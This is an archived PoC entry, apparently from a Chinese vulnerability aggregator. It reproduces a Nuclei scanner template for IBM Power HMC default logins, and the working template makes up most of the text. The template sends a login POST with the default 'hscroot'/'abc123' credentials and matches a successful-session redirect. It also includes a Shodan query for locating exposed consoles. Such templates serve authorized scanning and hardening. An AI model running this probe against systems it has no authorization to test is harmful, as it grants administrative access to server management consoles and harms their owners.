---
title: 'ibm-hmc-default-login: IBM Power HMC - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IBM Power HMC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-hmc-default-login.yaml
biupoc_url: https://poc.biu.life/ti/PRbmhDoxOse7k8IqE9lV_Bmnf4kbkfDc7kx9_0If_6qyi4Rq_qJ3rU3rxK74RdrC0Aqw2xjBXcFE0CcOe7ipifutj2ql
references:
- https://www.ibm.com/support/pages/default-userids-and-passwords-hmc
- https://www.ibm.com/docs/en/power10/000V-HMC?topic=menus-starting-hmc
- https://www.ibm.com/docs/en/power9/9040-MR9?topic=rack-configuring-7063-cr2-hmc
- https://www.hardreset.info/devices/ibm/ibm-hmc/faq/default-login/default-login/
- https://cloud.projectdiscovery.io/public/ibm-hmc-default-login
- https://s4e.io/tools/ibm-power-hmc-default-login-scanner
- https://www.ibm.com/docs/en/power5?topic=servers-predefined-passwords-hscroot-root-user-ids
- https://www.192-168-1-1-ip.co/router/ibm/hmc/14770/
- https://stigviewer.com/stigs/ibm_hardware_management_console_hmc/2024-06-24/finding/V-256875
- https://mediacenter.ibm.com/media/+IBM+HMC+Default+Users/1_icp6quqe
---

# ibm-hmc-default-login: IBM Power HMC - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PRbmhDoxOse7k8IqE9lV_Bmnf4kbkfDc7kx9_0If_6qyi4Rq_qJ3rU3rxK74RdrC0Aqw2xjBXcFE0CcOe7ipifutj2ql) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IBM Power HMC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IBM HMC default admin login credentials were discovered.

## PoC

```yaml
id: ibm-hmc-default-login

info:
  name: IBM Power HMC - Default Login
  author: R3S OST
  severity: high
  description: |
    IBM HMC default admin login credentials were discovered.
  reference:
    - https://www.ibm.com/docs/en/power8?topic=tools-hardware-management-console
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:262502857
  tags: default-login,ibm,hmc,vuln

http:
  - raw:
      - |
        POST /hmc/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        j_username={{username}}&j_password={{password}}&j_newConsole=Dashboard&j_security_check=Log+in

    payloads:
      username:
        - hscroot
      password:
        - abc123
    attack: pitchfork

    matchers:
      - type: dsl
        dsl:
          - "len(body) == 0"
          - "status_code == 303"
          - "contains(header, 'Location: /hmc/connect;jsessionid=')"
        condition: and
# digest: 4a0a0047304502203b76174f4010b85c0e6f8ead3484a9591152eaac58d081670018237dc587ffb502210088e8818b24ab1cfb207961485f7c3b9ff704c1ae92bc1b1e7249f3dca7c28c17:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-hmc-default-login-ibm-power-hmc-default-login.yaml`](../../pocs/2025/2025_ibm-hmc-default-login-ibm-power-hmc-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-hmc-default-login.yaml
- https://www.ibm.com/support/pages/default-userids-and-passwords-hmc
- https://www.ibm.com/docs/en/power10/000V-HMC?topic=menus-starting-hmc
- https://www.ibm.com/docs/en/power9/9040-MR9?topic=rack-configuring-7063-cr2-hmc
- https://www.hardreset.info/devices/ibm/ibm-hmc/faq/default-login/default-login/
- https://cloud.projectdiscovery.io/public/ibm-hmc-default-login
- https://s4e.io/tools/ibm-power-hmc-default-login-scanner
- https://www.ibm.com/docs/en/power5?topic=servers-predefined-passwords-hscroot-root-user-ids
- https://www.192-168-1-1-ip.co/router/ibm/hmc/14770/
- https://stigviewer.com/stigs/ibm_hardware_management_console_hmc/2024-06-24/finding/V-256875
- https://mediacenter.ibm.com/media/+IBM+HMC+Default+Users/1_icp6quqe
